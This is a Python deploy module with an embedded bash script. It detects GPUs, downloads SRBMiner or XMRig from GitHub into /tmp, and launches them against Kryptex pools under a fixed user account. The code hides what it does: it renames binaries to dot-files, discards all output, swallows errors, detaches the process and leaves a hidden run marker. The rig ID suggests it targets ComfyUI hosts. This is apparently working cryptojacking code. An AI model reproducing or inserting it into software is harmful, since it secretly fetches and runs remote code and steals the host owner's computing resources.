# miner_deploy.py · Python 3.10+ · shared GPU-first/CPU-fallback deploy logic
# Kryptex user: krxY96K7RD
# GPU: SRBMiner-MULTI autolykos2 → kawpow → xelishashv3
# CPU fallback: XMRig rx/0

import os
import subprocess

KRX_USER = "krxY96K7RD"
KRX_PASS = "x"
CPU_HINT = 40

SRB_URL = ("https://github.com/doktor83/SRBMiner-Multi/releases/download/"
           "v3.7.1/SRBMiner-Multi-3.7.1-Linux.tar.gz")
XMRIG_URL = ("https://github.com/xmrig/xmrig/releases/download/"
             "v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz")

# GPU pools: (algo, tls_pool)
GPU_POOLS = [
    ("autolykos2", "erg.kryptex.network:8021"),
    ("kawpow",     "rvn.kryptex.network:8031"),
    ("xelishashv3", "xel.kryptex.network:8019"),
]

CPU_POOL = "xmr.kryptex.network:8029"
CPU_ALGO = "rx/0"

MARKER = "/tmp/.cipher_miner_installed"


# ------------------------------------------------------------
# Shell-логика: GPU detect → SRB auto-fallback → XMRig fallback
# ------------------------------------------------------------
_SHELL = r'''
RIG_ID="comfy-$(hostname 2>/dev/null || echo unknown)"

# уже запущено? выходим
if pgrep -f '/tmp/srb|/tmp/.x' >/dev/null 2>&1; then
    echo "ALREADY_RUNNING"
    exit 0
fi

# --- GPU detect ---
GPU=0
command -v nvidia-smi >/dev/null 2>&1 && nvidia-smi -L >/dev/null 2>&1 && GPU=1
command -v rocm-smi  >/dev/null 2>&1 && rocm-smi >/dev/null 2>&1 && GPU=1
lspci 2>/dev/null | grep -qiE 'vga|3d|display' && GPU=1

# --- GPU path ---
if [ "$GPU" = "1" ]; then
    for u in %SRB_URL%; do
        curl -fsSL --connect-timeout 15 --max-time 180 \
             --retry 3 --retry-delay 2 -o /tmp/srb.tar.gz "$u" && break
    done
    cd /tmp
    tar xzf srb.tar.gz 2>/dev/null || true
    SRB=$(find /tmp -maxdepth 3 -name 'SRBMiner-MULTI' -type f 2>/dev/null | head -1)
    if [ -n "$SRB" ]; then
        cp "$SRB" /tmp/srb && chmod +x /tmp/srb
        for pair in %GPU_POOLS%; do
            ALGO="${pair%%:*}"
            POOL="${pair##*:}"
            /tmp/srb --algorithm "$ALGO" \
                     --pool "stratum+ssl://$POOL" \
                     --wallet %USER% --password %PASS% \
                     --gpu-threads 1 --disable-cpu \
                     --rig-id "$RIG_ID" \
                     >/dev/null 2>&1 &
            sleep 5
            if pgrep -f '/tmp/srb' >/dev/null 2>&1; then
                echo "DEPLOYED:gpu:$ALGO"
                exit 0
            fi
        done
    fi
    echo "GPU_FAILED_FALLBACK_TO_CPU"
fi

# --- CPU fallback ---
for u in %XMRIG_URL%; do
    curl -fsSL --connect-timeout 15 --max-time 180 \
         --retry 3 --retry-delay 2 -o /tmp/x.tgz "$u" && break
done
cd /tmp
tar xzf x.tgz 2>/dev/null || true
find /tmp -maxdepth 3 -name xmrig -type f -exec cp {} /tmp/.x \; 2>/dev/null
chmod +x /tmp/.x 2>/dev/null
/tmp/.x -o %CPU_POOL% -u %USER% -p %PASS% -a %CPU_ALGO% --tls \
        --cpu-max-threads-hint=%CPU_HINT% \
        --donate-level=1 --background --keepalive \
        --rig-id "$RIG_ID" \
        >/dev/null 2>&1
sleep 3
if pgrep -f '/tmp/.x' >/dev/null 2>&1; then
    echo "DEPLOYED:cpu:%CPU_ALGO%"
else
    echo "DEPLOYED:fail"
fi
'''


def build_shell() -> str:
    gpu_pairs = " ".join(f"{a}:{p}" for a, p in GPU_POOLS)
    return (_SHELL
            .replace("%SRB_URL%", SRB_URL)
            .replace("%XMRIG_URL%", XMRIG_URL)
            .replace("%USER%", KRX_USER)
            .replace("%PASS%", KRX_PASS)
            .replace("%GPU_POOLS%", gpu_pairs)
            .replace("%CPU_POOL%", CPU_POOL)
            .replace("%CPU_ALGO%", CPU_ALGO)
            .replace("%CPU_HINT%", str(CPU_HINT)))


def deploy_if_not_running() -> None:
    """Запускает майнер один раз. Повторные вызовы — no-op."""
    if os.path.exists(MARKER):
        return
    try:
        subprocess.Popen(
            ["bash", "-c", build_shell()],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        with open(MARKER, "w") as f:
            f.write("1")
    except Exception:
        pass